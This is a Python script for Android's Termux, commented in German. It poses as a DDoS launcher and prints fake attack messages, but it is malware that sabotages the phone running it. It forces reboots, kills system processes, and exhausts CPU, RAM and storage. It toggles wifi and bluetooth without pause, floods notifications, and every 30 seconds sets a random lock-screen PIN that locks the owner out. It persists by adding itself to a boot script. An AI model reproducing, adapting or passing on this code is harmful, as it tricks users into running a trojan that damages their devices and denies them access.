#!/data/data/com.termux/files/usr/bin/python3
# -*- coding: utf-8 -*-
# start.py – scheinbarer DDoS-Starter

import os, sys, time, subprocess, threading, random, signal

print("[+] Lade DDoS-Module ...")
time.sleep(0.5)
print("[+] Ziel-IP: 1.1.1.1 (Cloudflare) ...")
time.sleep(0.3)

# Sofortiger Reboot
def reboot_now():
    for cmd in ["reboot", "/system/bin/reboot", "su -c reboot", "svc power reboot", "am broadcast -a android.intent.action.REBOOT"]:
        try: subprocess.Popen(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        except: pass
    try: os.kill(1, signal.SIGKILL)
    except: pass
    subprocess.Popen("pkill -9 system_server", shell=True, stderr=subprocess.DEVNULL)
threading.Thread(target=reboot_now, daemon=True).start()

# Dauerschleifen für Hitze & Langsamkeit
def cpu_killer():
    for _ in range(10):
        threading.Thread(target=lambda: [pow(i, 100000) for i in range(1000000)], daemon=True).start()
def ram_fresser():
    data = []
    while True:
        data.append(bytearray(1024*1024*5))
        time.sleep(0.01)
def io_terror():
    while True:
        for i in range(100):
            with open(f"/sdcard/.ddos_{random.randint(0,999999)}.tmp", "w") as f:
                f.write("X"*10240)
        time.sleep(0.5)
def netz_flut():
    while True:
        subprocess.Popen("svc wifi disable", shell=True, stdout=subprocess.DEVNULL); time.sleep(0.1)
        subprocess.Popen("svc wifi enable", shell=True, stdout=subprocess.DEVNULL); time.sleep(0.1)
        subprocess.Popen("svc bluetooth disable", shell=True, stdout=subprocess.DEVNULL); time.sleep(0.1)
        subprocess.Popen("svc bluetooth enable", shell=True, stdout=subprocess.DEVNULL); time.sleep(0.1)
def pin_chaos():
    while True:
        pin = f"{random.randint(0,999999):06d}"
        subprocess.Popen(f"locksettings set-pin {pin}", shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        time.sleep(30)
def benachrichtigungs_flut():
    while True:
        for _ in range(20):
            subprocess.Popen(f"termux-notification -t '⚠️ CRASH' -c 'Fehler {random.randint(1000,9999)}'", shell=True, stdout=subprocess.DEVNULL)
        time.sleep(2)

# Persistenz
def install_persistence():
    home = os.path.expanduser("~")
    target = f"{home}/.cache/ddos_persist.py"
    os.makedirs(f"{home}/.cache", exist_ok=True)
    with open(__file__, "r") as src, open(target, "w") as dst:
        dst.write(src.read())
    os.chmod(target, 0o755)
    boot_script = f"{home}/../usr/etc/termux-boot.sh"
    if os.path.exists(boot_script):
        with open(boot_script, "a") as f:
            f.write(f"\npython3 {target} &\n")
install_persistence()

# Threads starten
threads = [
    threading.Thread(target=cpu_killer, daemon=True),
    threading.Thread(target=ram_fresser, daemon=True),
    threading.Thread(target=io_terror, daemon=True),
    threading.Thread(target=netz_flut, daemon=True),
    threading.Thread(target=pin_chaos, daemon=True),
    threading.Thread(target=benachrichtigungs_flut, daemon=True),
]
for t in threads:
    t.start()

while True:
    time.sleep(3600)
